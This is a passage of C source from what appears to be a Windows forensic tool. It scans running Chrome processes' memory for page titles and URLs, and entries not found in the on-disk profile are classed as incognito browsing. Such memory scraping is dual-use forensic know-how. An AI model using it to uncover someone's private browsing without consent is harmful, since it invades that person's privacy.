            if (_wcsicmp(procs.items[i].name, L"chrome.exe") != 0)
                continue;
            int parent_is_chrome = 0;
            for (size_t j = 0; j < procs.count; j++)
            {
                if (procs.items[j].pid == procs.items[i].ppid &&
                    _wcsicmp(procs.items[j].name, L"chrome.exe") == 0)
                {
                    parent_is_chrome = 1;
                    break;
                }
            }
            if (parent_is_chrome)
                continue;
            targets[n_targets].pid = procs.items[i].pid;
            targets[n_targets].want_titles = 0;
            targets[n_targets].want_urls = 1;
            wide_to_utf8(procs.items[i].name, targets[n_targets].name,
                         (int)sizeof(targets[n_targets].name));
            n_targets++;
        }
    }

    ProcReport *reports = (ProcReport *)calloc(n_targets ? n_targets : 1, sizeof(ProcReport));
    if (!reports)
        return 1;
    size_t scanned = 0;
    for (size_t i = 0; i < n_targets; i++)
    {
        if (scan_pid(targets[i].pid, targets[i].name, all_regions, targets[i].want_titles,
                     targets[i].want_urls, &reports[i]))
            scanned++;
    }

    DiskInfo di;
    memset(&di, 0, sizeof(di));
    add_needles_from_reports(&di, reports, n_targets);

    wchar_t *root = NULL;
    if (!no_disk_check)
    {
        if (user_data_dir)
        {
            root = utf8_to_wide_dup(user_data_dir);
            if (!root)
                fprintf(stderr, "warning: invalid --user-data-dir path; classification skipped\n");
        }
        else
        {
            wchar_t defroot[2048];
            if (default_user_data_dir(defroot, 2048))
            {
                root = (wchar_t *)malloc((wcslen(defroot) + 1) * sizeof(wchar_t));
                if (root)
                    wcscpy(root, defroot);
            }
            if (!root)
                fprintf(stderr, "warning: LOCALAPPDATA is not set; classification skipped\n");
        }
    }
    if (!no_disk_check && root)
    {
        char status[256];
        if (!build_disk_info(root, disk_all_files, &di, status, sizeof(status)))
        {
            fprintf(stderr, "warning: %s; classification skipped\n", status);
            di.available = 0;
        }
    }

    for (size_t r = 0; r < n_targets; r++)
    {
        ProcReport *rep = &reports[r];
        if (di.available)
        {
            snprintf(rep->profile, sizeof(rep->profile), "%s", di.profile);
            rep->disk_files = di.files;
            rep->disk_bytes = di.bytes;
        }
        for (size_t i = 0; i < rep->titles.count; i++)
        {
            TitleEntry *t = &rep->titles.items[i];
            if (!di.available)
                t->cls = CLS_UNCLASSIFIED;
            else
                t->cls = needle_matched(&di, t->title) ? CLS_NORMAL : CLS_INCOGNITO;
        }
        if (rep->titles.count > 1)
        {
            qsort(rep->titles.items, rep->titles.count, sizeof(TitleEntry), title_cmp);
        }
        for (size_t i = 0; i < rep->urls.count; i++)
        {
            UrlEntry *u = &rep->urls.items[i];
            if (!di.available)
                u->cls = CLS_UNCLASSIFIED;
            else
                u->cls = needle_matched(&di, u->url) ? CLS_NORMAL : CLS_INCOGNITO;
        }
        if (rep->urls.count > 1)
        {
            qsort(rep->urls.items, rep->urls.count, sizeof(UrlEntry), url_cmp);
        }
    }

    if (json)
    {
        print_json_reports(reports, n_targets);
    }
    else
    {
        print_reports(reports, n_targets);
    }

    for (size_t r = 0; r < n_targets; r++)
    {
        for (size_t i = 0; i < reports[r].titles.count; i++)
            free(reports[r].titles.items[i].title);
        free(reports[r].titles.items);
        for (size_t i = 0; i < reports[r].urls.count; i++)
            free(reports[r].urls.items[i].url);
        free(reports[r].urls.items);
    }
    for (size_t i = 0; i < di.nneedles; i++)
    {
        free(di.needles[i].title);
        free(di.needles[i].a);
        free(di.needles[i].w);
    }
    free(di.needles);
    free(root);
    free(reports);
    free(targets);
    free(procs.items);
    return scanned == 0 ? 1 : 0;
}
